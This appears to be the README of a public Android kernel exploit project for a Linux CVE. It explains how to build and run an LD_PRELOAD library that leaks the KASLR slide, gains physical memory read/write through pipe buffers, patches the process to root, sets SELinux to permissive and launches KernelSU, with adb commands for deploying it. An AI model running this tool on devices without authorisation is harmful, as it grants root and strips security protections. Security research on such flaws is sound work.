# CVE-2026-43499-root-KernelSU

Local privilege escalation adapted for kernel vulnerability CVE-2026-43499, with embedded KernelSU. The build produces `preload.so`; on successful exploitation, KernelSU starts in `late-load` mode (jailbreak mode). Supports generating `target.h` from `(xbl_config.img / vendor_boot.img) + boot.img`, or via other supported flows.

**Chinese documentation:** [README.md](README.md)

Related projects:

- [Linuxoid-cn/CVE-2026-43499-Poc-Analysis](https://github.com/Linuxoid-cn/CVE-2026-43499-Poc-Analysis/)
- [x-spy/CVE-2026-43499-popsicle](https://github.com/x-spy/CVE-2026-43499-popsicle)
- [Colorful-glassblock/duchamp-root](https://github.com/Colorful-glassblock/duchamp-root)

>[!IMPORTANT]
>The unauthorized exploitation of vulnerabilities to damage, compromise, or gain access to computer systems is prohibited by law. This project is provided strictly for research, educational, and learning purposes, and may only be used in systems and environments for which prior authorization has been granted. Any use of this project is undertaken at the user's own risk. The authors and contributors assume no liability for any misuse of this project or for any damages, losses, or legal consequences resulting from its use.
>
>**Disclaimer (Chinese original in README.md):** Unauthorized use of vulnerabilities to damage, compromise, or gain unauthorized access to computer systems may violate applicable laws. This project is intended only for security research, learning, and testing on systems and environments where you have lawful authorization. Any direct or indirect loss, legal liability, or other consequences arising from use, misuse, or modification of this project are borne solely by the user; the authors and contributors assume no responsibility.

## Affected versions

**You are in scope for this vulnerability when your kernel version matches {Linux Kernel}:**

- Linux Kernel < commit **3bfdc63936dd4773109b7b8c280c0f3b5ae7d349**

- **2.6.39** <= {Linux Kernel} < **6.1.175**
- **6.2** <= {Linux Kernel} < **6.6.140**
- **6.7** <= {Linux Kernel} < **6.12.86**
- **6.13** <= {Linux Kernel} < **6.18.27**
- **6.19** <= {Linux Kernel} < **7.0.4**

## Current status

| Target | Status |
| --- | --- |
| `rodin` (default) | Verified |
| Other `src/targets/*` | Reference only |

## Directory layout

```text
.
├── Makefile
├── build/
│   └── embed/
│       └── ksud                 # KernelSU userspace binary embedded in preload.so
├── tools/
│   ├── generate_target.py       # Unified target.h generator for this repo
│   └── vendor/                  # Vendor helper scripts synced from upstream tooling
└── src/
    ├── main.c                   # Main exploit flow
    ├── preload.c                # LD_PRELOAD constructor + ksud write/launch
    ├── root.c                   # cred/seccomp/SELinux/root patch
    ├── slide.c                  # pselect KASLR slide leak
    ├── fops.c                   # pselect/FOPS route
    ├── pipe.c                   # pipe-buffer phys R/W primitive
    ├── ksud_blob.S              # .incbin build/embed/ksud
    ├── kernelsnitch/            # KernelSnitch helpers
    └── targets/
        ├── rodin/
        ├── beryl/
        └── ...
```

## Build

### Dependencies

- Linux host
- Android NDK
  - Default path: `~/android-ndk-r29`
  - Or set: `ANDROID_NDK_HOME` / `ANDROID_NDK_ROOT` / `NDK_ROOT`
- `make`
- `git`

### Build

```bash
make PROJECT=<target> -j$(nproc)
```

Output:

```text
build/<target>/bin/preload.so
```

### List available targets

```bash
make list-projects
```

## Generating target.h

This repository ships a unified target generation toolkit:

```text
tools/generate_target.py
tools/vendor/generate_target.py
tools/vendor/generate_target_2.py
tools/vendor/detect_offset.py
```

`tools/generate_target.py` is the entry point. It wraps the parent-directory target generation flow and emits a complete `src/targets/<project>/target.h` tailored to this repository’s sources.

The script does not require `CONFIG_DEBUG_INFO_BTF=y` in IKCONFIG. If struct field offsets or per-CPU `entry_task` layout cannot be verified, it prints a warning and continues.

If the images have no usable BTF, e.g.:

```text
有效 vmlinux BTF 候选不唯一: []
```

(the message may appear in Chinese in tool output)

the generator enters **no-BTF fallback**:

- Continues recovering function/global symbol offsets from kallsyms in the current `boot.img`;
- Struct field/layout macros that cannot be recovered from BTF inherit a template target (default: `rodin`);
- The generated header includes a warning at the top noting `without BTF` and which template was used;
- Such headers should compile, but on-device reliability must be validated.

You can choose the fallback template:

```bash
tools/generate_target.py --project <project> --boot boot.img --profile profile.json --template-target rodin
# or
TARGET_TEMPLATE=rodin tools/generate_target.py --project <project> --boot boot.img --profile profile.json
```

#### 1. Generate from boot.img + profile JSON

```bash
make generate-target PROJECT=<project> BOOT=/path/to/boot.img PROFILE=/path/to/profile.json
```

Default output path:

```text
src/targets/<project>/target.h
```

Or invoke the script directly:

```bash
tools/generate_target.py --project <project> --boot /path/to/boot.img --profile /path/to/profile.json
```

`profile.json` must include physical address fields, for example:

```json
{
  "p0_phys_offset": "0x40000000",
  "p0_kernel_phys_load": "0x40000000"
}
```

#### 2. Detect profile from a rooted ADB device

Profile only:

```bash
make detect-profile PROFILE_OUT=profile.json
```

Detect profile and generate target in one step:

```bash
tools/generate_target.py --project <project> --boot /path/to/boot.img \
  --detect-adb-and-generate --profile-out profile.json
```

#### 3. Generate from (xbl_config.img / vendor_boot.img) + boot.img

Additional entry points from the parent generator:

```bash
tools/generate_target.py --project <project> --boot boot.img --xbl-config xbl_config.img

tools/generate_target.py --project <project> --boot boot.img --mtk-vendor-boot vendor_boot.img

tools/generate_target.py --project <project> --boot boot.img --mtk-partitions /path/to/partitions
```

##### Examples

```bash
make generate-target PROJECT=rodin BOOT=../rodin/boot_a PROFILE=../profile.json
make generate-target PROJECT=beryl BOOT=../beryl/boot.img PROFILE=../profile.json
```

Successful run looks like:

```text
生成成功: .../src/targets/<project>/target.h
kernel SHA-256: <sha256>
target macros: 168
```

(`生成成功` is the Chinese success line emitted by the tool.)

For `rodin`, the device-verified value is kept by default:

```c
#define MM_STRUCT_SZ 0x500
```

To override:

```bash
tools/generate_target.py --project rodin --boot boot.img --profile profile.json --mm-struct-sz 0x...
```

## Adding a new target

Recommended: generate from a matching boot image and profile:

```bash
make generate-target PROJECT=<project> BOOT=/path/to/boot.img PROFILE=/path/to/profile.json
make PROJECT=<project> -j$(nproc)
```

A complete target header includes:

- Direct map / physical profile constants
- KASLR slide object offsets
- task / cred / SELinux offsets
- pipe / fops / configfs offsets
- pselect layout values, e.g. `PSELECT_WAITER_WORD_SHIFT`
- `MM_STRUCT_SZ` and KernelSnitch tuning values

## Running

Defaults are baked into the sources. Set `LD_PRELOAD` and run any program (e.g. `toybox id`).

```bash
adb push build/rodin/bin/preload.so /data/local/tmp/preload.so
adb shell 'chmod 755 /data/local/tmp/preload.so'
adb shell 'LD_PRELOAD=/data/local/tmp/preload.so /system/bin/toybox id'
```

## Default runtime options

| Setting | Default | Description |
| --- | --- | --- |
| `KSUD_LATE_LOAD` | `1` | Run `ksud late-load` |
| `KSUD_ALLOW_SHELL` | `1` | Pass `--allow-shell` |
| `KSUD_PACKAGE` | `me.weishu.kernelsu` | Manager package name passed to ksud (may not take effect) |
| `KSUD_DST` | `/data/local/tmp/ksud` | Path where embedded ksud is written |
| `KSUD_SKIP_WRITE` | `0` | Write embedded ksud by default |
| `KSUD_DEFER_TO_PARENT` | `1` | Start ksud from patched parent/current process path |
| `ROOT_PATCH_SELF` | `1` | Patch current process to uid 0 |
| `DISABLE_SELINUX` | `1` | Set SELinux enforcing to permissive during root patch |
| `ROOT_EXIT_SLEEP` | unset / `0` | No extra sleep before return |

Default ksud command:

```bash
/data/local/tmp/ksud late-load --allow-shell --package-name me.weishu.kernelsu
```

Override at runtime with environment variables, e.g.:

```bash
adb shell 'KSUD_PACKAGE=com.example.manager LD_PRELOAD=/data/local/tmp/preload.so /system/bin/toybox id'
```

Reuse an already-written `ksud`:

```bash
adb shell 'KSUD_SKIP_WRITE=1 LD_PRELOAD=/data/local/tmp/preload.so /system/bin/toybox id'
```

## Clean

```bash
make clean
```

`make clean` keeps `build/embed/ksud` because `src/ksud_blob.S` embeds it via:

```asm
.incbin "build/embed/ksud"
```

If manual cleaning removed `build/embed/ksud`, restore it:

```bash
git checkout -- build/embed/ksud
```

## FAQ

### `.incbin "build/embed/ksud"` not found

Restore the embedded payload and rebuild:

```bash
git checkout -- build/embed/ksud
make PROJECT=rodin -j$(nproc)
```

### FOPS route returns `success=0`

`rodin` expects the legacy/simple pselect layout:

```text
pselect fdset simple layout shift=0
pselect returned attempt=1 ret=9 ... success=1
```

If failed attempts left the device in a bad state, reboot and retry:

```bash
adb reboot
```

### `F_SETPIPE_SZ` returns `EPERM`

Usually stale state from failed attempts; reboot is the fastest fix:

```bash
adb reboot
```

### `ksud` starts but `/proc/modules` has no KernelSU

Check logs:

```bash
adb shell 'cat /data/local/tmp/ksud.log /data/local/tmp/ksud.preload.log 2>/dev/null || true'
```

Run manually in a root shell if needed:

```bash
/data/local/tmp/ksud late-load --allow-shell --package-name me.weishu.kernelsu
```

## License

GPL-3.0. See [`LICENSE`](LICENSE).